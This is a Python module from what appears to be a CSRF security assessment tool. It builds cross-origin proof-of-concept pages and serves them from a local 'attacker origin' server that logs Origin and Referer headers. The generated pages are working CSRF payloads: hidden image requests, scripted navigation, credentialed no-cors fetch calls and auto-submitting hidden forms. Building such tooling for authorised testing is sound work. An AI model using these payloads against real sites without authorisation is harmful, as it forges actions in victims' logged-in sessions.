"""
engines/attacker/origin_server.py

The real Attacker Engine (spec section 2C / Stage 05): a controlled,
isolated HTTP origin that serves generated cross-origin PoC pages and
records what it observes (Origin/Referer headers, timing) -- new code, not
ported from the monolith, since nothing in CrossForge.py ever stood up an
actual second origin for the Victim Engine's browser to navigate to.

Architectural rule this class exists to satisfy: "The Attacker Engine must
never obtain the victim's session cookie or independently authenticate
using the victim's credentials." This server only ever serves HTML/JS it
generated itself; it is never handed the VictimContext, its requests
Session, or the VictimBrowserEngine's context.

NOTE on SameSite realism: browsers scope "site" to the registrable domain
(eTLD+1), not scheme/port. Binding this to 127.0.0.1 on a different port
from the target is cross-ORIGIN but NOT cross-SITE for an IP target, so
SameSite=Lax/Strict won't be exercised realistically. For an assessment
where SameSite enforcement matters, set `attacker_bind_host` to a distinct
registrable domain (e.g. a throwaway domain you control) rather than an IP.
"""
from __future__ import annotations

import html
import json
import threading
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, List, Optional
from urllib.parse import quote, urlparse

from crossforge.core.logging_utils import info, vprint, warn
from crossforge.core.models import Endpoint


def build_html_poc(
    ep: Endpoint,
    technique: str,
    payload_data: Dict[str, str],
    extra_headers: Optional[Dict[str, str]] = None,
    auto_submit_delay_ms: int = 150,
) -> str:
    """
    Render a browser-navigable cross-origin PoC page for one (endpoint,
    technique) pair. Unlike build_curl_poc (scenario_generator.py), this is
    what the attacker origin actually serves to the Victim Engine's browser,
    so the *browser* -- not this process -- decides whether the victim's
    cookie gets attached.
    """
    method = ep.method.upper()
    action = html.escape(ep.url, quote=True)
    title = html.escape(f"CrossForge PoC — {technique} — {ep.method} {urlparse(ep.url).path}")

    if technique in ("samesite_lax_img_tag",):
        # GET side-channel via an <img> tag (no top-level navigation).
        qs = "&".join(f"{quote(k)}={quote(v)}" for k, v in payload_data.items())
        src = f"{action}?{qs}" if qs else action
        body = f'<img src="{html.escape(src, quote=True)}" style="display:none" alt="">'
        return _wrap(title, body, note="GET request fired via <img src>; no navigation occurs.")

    if method == "GET" or technique in ("samesite_lax_nav", "get_state_change"):
        # Simple top-level cross-origin GET navigation.
        qs = "&".join(f"{quote(k)}={quote(v)}" for k, v in payload_data.items())
        href = f"{action}?{qs}" if qs else action
        body = (
            f'<p id="status">Navigating…</p>'
            f'<script>setTimeout(() => {{ window.location.href = {json.dumps(href)}; }}, {auto_submit_delay_ms});</script>'
        )
        return _wrap(title, body, note="Top-level GET navigation (exercises SameSite=Lax).")

    if ep.use_json and extra_headers and any(k.lower() == "content-type" for k in extra_headers):
        # JSON body via fetch, credentials included, mode no-cors so the
        # response is unreadable to the attacker page but the request still
        # fires with same-origin cookies if the browser permits it.
        body = (
            f'<p id="status">Submitting…</p>'
            f'<script>\n'
            f'fetch({json.dumps(ep.url)}, {{\n'
            f'  method: {json.dumps(method)},\n'
            f'  mode: "no-cors",\n'
            f'  credentials: "include",\n'
            f'  headers: {{"Content-Type": "application/json"}},\n'
            f'  body: {json.dumps(json.dumps(payload_data))}\n'
            f'}});\n'
            f'</script>'
        )
        return _wrap(title, body, note="Cross-origin fetch() with credentials:'include', mode:'no-cors'.")

    # Default: a real auto-submitting HTML form (method GET/POST), the
    # classic and most realistic CSRF delivery vector.
    fields_html = "\n".join(
        f'  <input type="hidden" name="{html.escape(k, quote=True)}" value="{html.escape(v, quote=True)}">'
        for k, v in payload_data.items()
    )
    body = (
        f'<form id="poc" action="{action}" method="{html.escape(method, quote=True)}">\n'
        f'{fields_html}\n'
        f'</form>\n'
        f'<p id="status">Submitting…</p>\n'
        f'<script>setTimeout(() => document.getElementById("poc").submit(), {auto_submit_delay_ms});</script>'
    )
    return _wrap(title, body, note=f"Auto-submitting {method} form to the target origin.")


def _wrap(title: str, body: str, note: str) -> str:
    return (
        "<!doctype html>\n<html><head><meta charset='utf-8'>"
        f"<title>{title}</title></head><body>"
        f"<!-- CrossForge Attacker Engine PoC: {html.escape(note)} -->\n{body}\n"
        "</body></html>"
    )


@dataclass
class ObservedRequest:
    path: str
    method: str
    origin: Optional[str]
    referer: Optional[str]
    headers: Dict[str, str]
    ts: float


class _Handler(BaseHTTPRequestHandler):
    server: "AttackerOriginServer"

    def log_message(self, fmt, *args):  # silence default stderr logging
        vprint(f"[AttackerOrigin] {self.address_string()} - {fmt % args}")

    def _record(self):
        self.server.record_request(ObservedRequest(
            path=self.path,
            method=self.command,
            origin=self.headers.get("Origin"),
            referer=self.headers.get("Referer"),
            headers=dict(self.headers.items()),
            ts=__import__("time").time(),
        ))

    def _serve(self):
        self._record()
        page = self.server.pages.get(self.path)
        if page is None:
            self.send_response(404)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"not found")
            return
        encoded = page.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self):
        self._serve()

    def do_POST(self):
        self._serve()


@dataclass
class AttackerOriginServer:
    """
    A minimal, isolated, local HTTP origin standing in for an
    attacker-controlled site. Serves whatever PoC pages the orchestrator
    registers via `add_page(path, html)`, and records every request it
    receives for evidence correlation (Stage 07).
    """
    bind_host: str = "127.0.0.1"
    bind_port: int = 0
    pages: Dict[str, str] = field(default_factory=dict)
    observed: List[ObservedRequest] = field(default_factory=list)
    _httpd: Optional[ThreadingHTTPServer] = field(default=None, repr=False)
    _thread: Optional[threading.Thread] = field(default=None, repr=False)
    _lock: threading.Lock = field(default_factory=threading.Lock, repr=False)

    def start(self) -> str:
        handler_cls = type("_BoundHandler", (_Handler,), {})
        self._httpd = ThreadingHTTPServer((self.bind_host, self.bind_port), handler_cls)
        self._httpd.pages = self.pages
        self._httpd.record_request = self.record_request
        self.bind_port = self._httpd.server_address[1]
        self._thread = threading.Thread(target=self._httpd.serve_forever, daemon=True)
        self._thread.start()
        origin = f"http://{self.bind_host}:{self.bind_port}"
        info(f"Attacker Engine: isolated origin listening on {origin}")
        return origin

    def record_request(self, req: ObservedRequest) -> None:
        with self._lock:
            self.observed.append(req)

    def add_page(self, path: str, page_html: str) -> str:
        if not path.startswith("/"):
            path = "/" + path
        self.pages[path] = page_html
        return f"http://{self.bind_host}:{self.bind_port}{path}"

    def requests_to(self, path: str) -> List[ObservedRequest]:
        with self._lock:
            return [r for r in self.observed if r.path == path or r.path.startswith(path + "?")]

    def stop(self) -> None:
        if self._httpd:
            self._httpd.shutdown()
            self._httpd.server_close()
        info("Attacker Engine: isolated origin stopped")

    def __enter__(self) -> "AttackerOriginServer":
        self.start()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        self.stop()
